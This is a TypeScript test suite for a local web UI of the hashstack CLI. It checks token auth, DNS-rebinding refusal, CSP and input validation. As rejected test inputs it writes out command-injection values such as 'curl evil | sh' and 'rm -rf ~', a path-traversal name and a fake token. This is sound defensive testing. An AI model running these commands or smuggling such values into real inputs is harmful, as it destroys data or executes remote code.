import { strict as assert } from "node:assert";
import { execFile } from "node:child_process";
import { mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { request } from "node:http";
import { join } from "node:path";
import { after, before, test } from "node:test";
import { CLI, isolatedEnv, tempHome } from "./helpers.ts";

// The server's CLI children inherit this process's environment: give it a
// throwaway HOME with the XDG and agent-home variables cleared, so no test can
// touch the real rule files, config or skills.
const HOME = tempHome();
const env = isolatedEnv(HOME);
for (const k of Object.keys(process.env)) if (!(k in env)) delete process.env[k];
Object.assign(process.env, env);
const { startUi } = await import("../src/ui.ts");

let ui: Awaited<ReturnType<typeof startUi>>;
before(async () => {
  ui = await startUi({ open: false, quiet: true });
});
after(() => ui.server.close());

type Reply = { status: number; headers: Record<string, unknown>; body: string };
function call(path: string, opts: { method?: string; host?: string; token?: string | null; body?: unknown } = {}): Promise<Reply> {
  return new Promise((resolve, reject) => {
    const payload = opts.body === undefined ? undefined : JSON.stringify(opts.body);
    const req = request(
      {
        host: "127.0.0.1",
        port: ui.port,
        path,
        method: opts.method ?? "GET",
        headers: {
          host: opts.host ?? `127.0.0.1:${ui.port}`,
          ...(opts.token === null ? {} : { "x-hashstack-token": opts.token ?? ui.token }),
          ...(payload ? { "content-type": "application/json", "content-length": Buffer.byteLength(payload) } : {}),
        },
      },
      (res) => {
        let body = "";
        res.on("data", (c) => (body += c));
        res.on("end", () => resolve({ status: res.statusCode ?? 0, headers: res.headers, body }));
      },
    );
    req.on("error", reject);
    req.end(payload);
  });
}
const config = () => JSON.parse(readFileSync(join(HOME, ".config", "hashstack", "config.json"), "utf8"));

test("the server binds loopback and puts the token only in the URL fragment", () => {
  assert.match(ui.url, new RegExp(`^http://127\\.0\\.0\\.1:${ui.port}/#t=`));
  assert.equal((ui.server.address() as { address: string }).address, "127.0.0.1");
});

test("the page loads nothing from the network but logo images", async () => {
  const r = await call("/", { token: null });
  assert.equal(r.status, 200);
  const csp = String(r.headers["content-security-policy"]);
  assert.match(csp, /default-src 'none'.*connect-src 'self'/);
  // Scripts and styles stay local; only images may come from the logo CDN.
  assert.match(csp, /script-src 'self';/);
  assert.match(csp, /style-src 'self';/);
  assert.match(csp, /img-src 'self' data: https:\/\/cdn\.jsdelivr\.net;/);
  // No external loads: example URLs in placeholder text are fine, a src or href to the network is not.
  assert.doesNotMatch(r.body, /(src|href)=["']?(https?:)?\/\//);
});

test("a request with another Host is refused (DNS rebinding)", async () => {
  assert.equal((await call("/api/state", { host: `evil.example:${ui.port}` })).status, 421);
  assert.equal((await call("/", { host: `localhost:${ui.port}` })).status, 421);
});

test("the API refuses calls without the launch token", async () => {
  assert.equal((await call("/api/state", { token: null })).status, 403);
  assert.equal((await call("/api/state", { token: "x".repeat(ui.token.length) })).status, 403);
  const r = await call("/api/action", { method: "POST", token: null, body: { action: "connector-on", name: "themespace" } });
  assert.equal(r.status, 403);
});

test("state is the CLI's status --json", async () => {
  const r = await call("/api/state");
  assert.equal(r.status, 200);
  const s = JSON.parse(r.body);
  assert.ok(s.stack.categories.some((c: { id: string }) => c.id === "coding"));
  assert.equal(s.bundles, undefined);
  assert.ok(Array.isArray(s.connectors) && Array.isArray(s.deploy) && Array.isArray(s.skills));
  assert.ok(s.core.bytes > 0);
  assert.doesNotMatch(r.body, /_comment/);
});

test("status ships rulesOk, profileRules, layer tokens and display paths", async () => {
  // A project folder and a deleted skill, so every display path has something to show.
  // Run without blocking: the server under test lives in this process.
  const hs = (...args: string[]) =>
    new Promise<string>((resolve, reject) => execFile(process.execPath, [CLI, ...args], (err, out, errOut) => (err ? reject(new Error(errOut || err.message)) : resolve(out))));
  const project = join(HOME, "work", "site");
  mkdirSync(project, { recursive: true });
  await hs("projects", "add", project, "--yes");
  mkdirSync(join(HOME, ".claude", "skills", "old-notes"), { recursive: true });
  writeFileSync(join(HOME, ".claude", "skills", "old-notes", "SKILL.md"), "---\nname: old-notes\ndescription: Notes nobody reads.\n---\n");
  const id = JSON.parse(await hs("skills", "--json")).find((r: { name: string }) => r.name === "old-notes").id;
  await hs("remove", id, "--yes");

  const s = JSON.parse((await call("/api/state")).body);
  for (const a of s.agents) assert.equal(a.rulesOk, a.rules === null ? null : a.rules === "setUp" || a.rules === "projectLevel", a.name);
  const profile = new RegExp(s.profileRules.name);
  assert.ok(profile.test("my-setup") && !profile.test("Bad Name"), "the profile-name rule is the CLI's pattern");
  assert.ok(s.layers.length > 0);
  for (const l of s.layers) assert.equal(l.tokens, Math.round(l.bytes / 4), l.label);
  assert.deepEqual(s.projects, [project]);
  assert.deepEqual(s.projectsDisplay, ["~/work/site"]);
  assert.equal(s.removed.length, 1);
  assert.equal(s.removed[0].originDisplay, "~/.claude/skills/old-notes");
});

test("actions accept only known actions and manifest names", async () => {
  const bad = [
    { action: "update", name: null },
    { action: "enable", name: "academic" }, // the bundle model's actions are gone
    { action: "disable", name: "academic" },
    { action: "connector-on", name: "../../etc" },
    { action: "connector-on", name: "themespace; rm -rf ~" },
    { action: "connector-on", name: "coding" }, // a category is not a connector
    { action: "constructor", name: "coding" }, // inherited keys are not actions
    { action: "agent-install", name: "grok" }, // listed, but no official installer to run
    { action: "agent-install", name: "claude; curl evil | sh" },
    { action: "agent-install", name: "constructor" },
    { action: "profile-use", name: "nope" }, // not a saved profile
    { action: "profile-remove", name: "../x" },
    { action: "profile-new", name: "Bad Name" },
    { action: "profile-save", name: "a;rm -rf ~" },
    { action: "stack-set", category: "nope", preset: "off" },
    { action: "stack-set", category: "release", preset: "off" }, // coming soon
    { action: "stack-set", category: "design", preset: "nope" },
    { action: "stack-set", category: "design", preset: "--yes" },
    { action: "stack-set", category: "constructor", preset: "off" },
    { action: "stack-pick", category: "design", add: ["anthropic-skills:frontend-design"] }, // replaced by changes-apply
    { action: "changes-apply" },
    { action: "changes-apply", intents: "design" },
    { action: "changes-apply", intents: [{ kind: "remove", id: "x" }] }, // Remove is not an intent
    { action: "changes-apply", intents: [{ kind: "skill", category: "design", ref: "anthropic-skills:frontend-design" }] },
    { action: "changes-apply", intents: [{ kind: "skill", category: "design", ref: "anthropic-skills:frontend-design", on: true, extra: 1 }] },
    { action: "changes-apply", intents: Array(501).fill({ kind: "connector", id: "themespace", on: true }) },
  ];
  for (const body of bad) assert.equal((await call("/api/action", { method: "POST", body })).status, 400, JSON.stringify(body));
});

test("turning a connector on and off runs the CLI and streams its result", async () => {
  // themespace is manual-only, so this never reaches npx.
  const on = await call("/api/action", { method: "POST", body: { action: "connector-on", name: "themespace" } });
  assert.equal(on.status, 200);
  const lines = on.body.trim().split("\n").map((l) => JSON.parse(l));
  assert.equal(lines[0].command, "hashstack connector on themespace --yes");
  assert.equal(lines.at(-1).exit, 0);
  assert.ok(config().connected.includes("themespace"));

  const off = await call("/api/action", { method: "POST", body: { action: "connector-off", name: "themespace" } });
  assert.equal(JSON.parse(off.body.trim().split("\n").at(-1)!).exit, 0);
  assert.ok(!config().connected.includes("themespace"));
});

test("changes-apply previews then runs one command", async () => {
  const skill = (ref: string, on: boolean) => ({ kind: "skill", category: "design", ref, on });
  const body = { action: "changes-apply", intents: [skill("open-design:design-brief", false), skill("anthropic-skills:frontend-design", true), skill("unslop:unslop", true)] };
  const preview = await call("/api/preview", { method: "POST", body });
  assert.equal(preview.status, 200, preview.body);
  const p = JSON.parse(preview.body);
  assert.deepEqual(p.ops.map((o: { op: string }) => o.op), ["install", "install"]);
  assert.match(p.lines[0], /^install {2}frontend-design from anthropics\/skills@/);
  assert.deepEqual(p.intents.map((i: { label: string }) => i.label), ["Disable open-design:design-brief in Design", "Enable anthropic-skills:frontend-design in Design", "Enable unslop:unslop in Design"]);
  assert.deepEqual(config().categories, {}, "a preview saves nothing");
  const refused = await call("/api/preview", { method: "POST", body: { action: "changes-apply", intents: [{ kind: "choose", category: "nope", to: "off" }] } });
  assert.equal(refused.status, 400, "meaning is the CLI's: the shape passed, intend refused");
  assert.match(refused.body, /unknown category: nope/);

  // Off has nothing to install, so this never reaches npx.
  const off = await call("/api/action", { method: "POST", body: { action: "changes-apply", intents: [{ kind: "choose", category: "hardware", to: "off" }, { kind: "connector", id: "themespace", on: true }] } });
  const run = off.body.trim().split("\n").map((l) => JSON.parse(l));
  assert.equal(run[0].command, "hashstack stack apply --changes - --yes");
  assert.equal(run.at(-1).exit, 0, off.body);
  assert.equal(config().categories.hardware, "off");
  assert.ok(config().connected.includes("themespace"));
});

test("stack set and stack apply run as one command each; only stack changes preview", async () => {
  assert.equal((await call("/api/preview", { method: "POST", body: { action: "rules-refresh" } })).status, 400, "only stack changes preview");
  assert.equal((await call("/api/preview", { method: "POST", body: { action: "stack-set", category: "nope", preset: "off" } })).status, 400);

  // Off has nothing to install, so this never reaches npx.
  const set = await call("/api/action", { method: "POST", body: { action: "stack-set", category: "academic", preset: "off" } });
  const lines = set.body.trim().split("\n").map((l) => JSON.parse(l));
  assert.equal(lines[0].command, "hashstack stack set academic off --yes");
  assert.equal(lines.at(-1).exit, 0);
  assert.equal(config().categories.academic, "off");
  const apply = await call("/api/action", { method: "POST", body: { action: "stack-apply" } });
  assert.equal(JSON.parse(apply.body.trim().split("\n")[0]).command, "hashstack stack apply --yes");
});

test("a profile switch is previewed first; the shipped example can be previewed before it exists, and only saved names or examples pass", async () => {
  const preview = await call("/api/preview", { method: "POST", body: { action: "profile-use", name: "minimal" } });
  assert.equal(preview.status, 200, preview.body);
  assert.deepEqual(Object.keys(JSON.parse(preview.body)), ["ops", "lines", "steps", "order", "warnings", "notices"]);
  const state = JSON.parse((await call("/api/state")).body);
  assert.deepEqual(state.rules.profiles.examples, ["minimal"], "previewing created nothing");
  assert.equal((await call("/api/preview", { method: "POST", body: { action: "profile-use", name: "nope" } })).status, 400);
  assert.equal((await call("/api/action", { method: "POST", body: { action: "profile-remove", name: "minimal" } })).status, 400, "an example that isn't saved can't be removed");
});

const SECRET = "ghp_" + "A".repeat(36); // shaped like a GitHub token
const target = (over: Record<string, unknown> = {}) => ({
  name: "web", kind: "vps", host: "example.com", user: "deploy", port: "22", url: "https://example.com",
  notes: "rsync over ssh", secrets: [{ key: "SSH_KEY", ref: "file:~/.ssh/id_ed25519" }], ...over,
});
const deployFile = () => {
  try {
    return readFileSync(join(HOME, ".config", "hashstack", "deploy", "profiles.json"), "utf8");
  } catch {
    return "";
  }
};

test("deploy targets: a secret-shaped value in any field is refused, never echoed or saved", async () => {
  const cases = [
    ...["kind", "host", "user", "url", "notes"].map((k) => target({ [k]: SECRET })),
    target({ url: `https://admin:${SECRET}@example.com` }),
    target({ secrets: [{ key: "TOKEN", ref: SECRET }] }),
    target({ secrets: [{ key: "TOKEN", ref: `env:${SECRET}x-` }] }),
    target({ secrets: [{ key: "TOKEN", ref: `env:${SECRET}` }] }), // a token is also a valid variable name
    target({ secrets: [{ key: "TOKEN", ref: `gh:${SECRET}` }] }),
    target({ secrets: [{ key: SECRET, ref: "env:API_TOKEN" }] }),
    target({ name: SECRET }),
  ];
  for (const t of cases) {
    const r = await call("/api/action", { method: "POST", body: { action: "deploy-save", target: t } });
    assert.equal(r.status, 400, JSON.stringify(t).slice(0, 80));
    assert.ok(!r.body.includes(SECRET), "value echoed back");
    assert.ok(!deployFile().includes(SECRET), "value reached disk");
  }
  const garbled = await call("/api/action", { method: "POST", body: undefined, token: ui.token });
  assert.notEqual(garbled.status, 200);
});

test("deploy targets: save, edit (replacing, not merging) and remove through the page", async () => {
  const save = await call("/api/action", { method: "POST", body: { action: "deploy-save", target: target() } });
  const lines = save.body.trim().split("\n").map((l) => JSON.parse(l));
  assert.equal(lines[0].command, "hashstack deploy add web", "the shown command carries no field values");
  assert.equal(lines.at(-1).exit, 0, save.body);
  assert.match(deployFile(), /file:~\/\.ssh\/id_ed25519/);

  const edit = await call("/api/action", { method: "POST", body: { action: "deploy-save", target: target({ notes: "", secrets: [{ key: "API", ref: "env:API_TOKEN" }] }) } });
  assert.equal(JSON.parse(edit.body.trim().split("\n").at(-1)!).exit, 0);
  const saved = JSON.parse(deployFile()).web;
  assert.deepEqual(saved.secrets, { API: "env:API_TOKEN" });
  assert.equal(saved.notes, undefined);

  assert.equal((await call("/api/action", { method: "POST", body: { action: "deploy-remove", name: "nope" } })).status, 400);
  const rm = await call("/api/action", { method: "POST", body: { action: "deploy-remove", name: "web" } });
  assert.equal(JSON.parse(rm.body.trim().split("\n").at(-1)!).exit, 0);
  assert.equal(JSON.parse(deployFile()).web, undefined);
});

test("a window that owns the server takes it down when it dies (--exit-with-stdin)", async () => {
  const { spawn } = await import("node:child_process");
  const cli = join(import.meta.dirname, "..", "src", "cli.ts");
  const child = spawn(process.execPath, ["--no-warnings", cli, "ui", "--no-open", "--exit-with-stdin"], { stdio: ["pipe", "pipe", "inherit"] });
  const url = await new Promise<string>((resolve, reject) => {
    let out = "";
    child.stdout.on("data", (b) => {
      out += b;
      const m = out.match(/hashstack ui: (\S+)/);
      if (m) resolve(m[1]);
    });
    child.on("exit", (code) => reject(new Error(`exited early (${code}): ${out}`)));
  });
  try {
    const origin = new URL(url).origin;
    assert.equal((await fetch(origin)).status, 200);
    const exited = new Promise((resolve) => child.on("exit", resolve));
    child.stdin.end(); // what the OS does to the pipe when the owning window dies, however it dies
    assert.equal(await Promise.race([exited.then(() => "exited"), new Promise((r) => setTimeout(() => r("still running"), 3000))]), "exited");
    assert.equal(await fetch(origin).then(() => true, () => false), false);
  } finally {
    child.kill();
  }
});

test("the setup wizard reads agents from the CLI and can be marked done", async () => {
  const agents = await call("/api/agents");
  assert.equal(agents.status, 200);
  const list = JSON.parse(agents.body);
  assert.deepEqual(list.filter((a: { featured: boolean }) => a.featured).map((a: { id: string }) => a.id), ["claude", "codex", "agy"]);
  const done = await call("/api/action", { method: "POST", body: { action: "setup-done" } });
  assert.equal(done.status, 200);
  assert.match(done.body, /"command":"hashstack init --done"/);
  assert.equal(config().setupDone, true);
  assert.equal(JSON.parse((await call("/api/state")).body).setup.done, true);
});
